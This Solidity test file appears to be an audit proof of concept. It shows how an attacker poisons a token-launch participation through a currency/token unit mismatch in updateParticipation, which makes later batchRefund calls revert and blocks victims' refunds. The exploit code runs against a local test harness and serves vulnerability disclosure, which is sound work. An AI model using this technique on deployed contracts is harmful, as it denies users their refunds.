// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_278_L09b1b2_r4 is ExhibitHarness {
    bytes32 constant GROUP = "group278";
    bytes32 constant V1_ID = "victim1part";
    bytes32 constant V2_ID = "victim2part";
    bytes32 constant A_VALID = "attackervalid";
    bytes32 constant A_POISON = "attackerpoison";
    bytes32 constant U_V1 = "useridv1";
    bytes32 constant U_V2 = "useridv2";
    bytes32 constant U_A1 = "userida1";
    bytes32 constant U_A2 = "userida2";

    address attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = vm.addr(0xA11CE);

        _setupGroupPriceTwo();

        // victims participate normally
        _participate(user1, U_V1, V1_ID, 1000e18);
        _participate(user2, U_V2, V2_ID, 500e18);

        // fund + register attacker
        vm.prank(admin.addr);
        currency.transfer(attacker, 4000e18);
        _victim(user1);
        _victim(user2);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        // attacker: one clean participation (used later) and one "poisoned" one
        vm.startPrank(attacker);
        currency.approve(address(launch), 4000e18);
        _doParticipate(U_A1, A_VALID, 500e18);
        _doParticipate(U_A2, A_POISON, 1000e18);
        vm.stopPrank();

        // ATTACK: updateParticipation adjusts userTokens by CURRENCY delta while
        // tokenAmount is tracked in TOKEN units (price = 2). userTokens becomes
        // 500e18 while tokenAmount is 750e18 -> any later refund underflows.
        _attackUpdate();

        // complete the group so refunds are possible
        vm.prank(manager);
        launch.setLaunchGroupStatus(GROUP, LaunchGroupStatus.COMPLETED);

        // probe before: operator batch refund of a fresh victim works
        bytes32[] memory beforeIds = new bytes32[](1);
        beforeIds[0] = V1_ID;
        bool okBefore = _probe(
            "batchRefund before attack",
            address(launch),
            abi.encodeWithSelector(Launch.batchRefund.selector, GROUP, beforeIds)
        );
        assertTrue(okBefore, "probe before failed");

        // attacker state-changing call between probes (legit claim of own refund)
        vm.prank(attacker);
        launch.claimRefund(_claimReq(A_VALID, U_A1), _sig(abi.encode(_claimReq(A_VALID, U_A1))));

        // probe after: a fresh batch refund that includes the attacker's poisoned
        // participation (and a fresh victim) now reverts entirely -> DoS
        bytes32[] memory afterIds = new bytes32[](2);
        afterIds[0] = V2_ID;
        afterIds[1] = A_POISON;
        bool okAfter = _probe(
            "batchRefund after attack",
            address(launch),
            abi.encodeWithSelector(Launch.batchRefund.selector, GROUP, afterIds)
        );
        assertFalse(okAfter, "batchRefund still succeeded");
    }

    function _setupGroupPriceTwo() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2e18, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(admin.addr);
        launch.createLaunchGroup(GROUP, address(currency), cfg, s);
    }

    function _participate(address who, bytes32 userId, bytes32 pid, uint256 tokenAmount) private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: pid,
            userId: userId,
            userAddress: who,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        vm.startPrank(who);
        currency.approve(address(launch), 2 * tokenAmount);
        launch.participate(r, _sig(abi.encode(r)));
        vm.stopPrank();
    }

    function _doParticipate(bytes32 userId, bytes32 pid, uint256 tokenAmount) private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: pid,
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        launch.participate(r, _sig(abi.encode(r)));
    }

    function _attackUpdate() private {
        UpdateParticipationRequest memory r = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: A_POISON,
            newLaunchParticipationId: "attackerpoison2",
            userId: U_A2,
            userAddress: attacker,
            tokenAmount: 750e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        vm.prank(attacker);
        launch.updateParticipation(r, _sig(abi.encode(r)));
        // sanity: poisoned state reached
        assertTrue(
            launch.getUserTokensByLaunchGroup(GROUP, U_A2) < launch.getParticipationInfo("attackerpoison2").tokenAmount,
            "poison not reached"
        );
    }

    function _claimReq(bytes32 pid, bytes32 userId) private view returns (ClaimRefundRequest memory) {
        return ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: pid,
            userId: userId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _sig(bytes memory encoded) private view returns (bytes memory) {
        return _signRequest(encoded);
    }
}
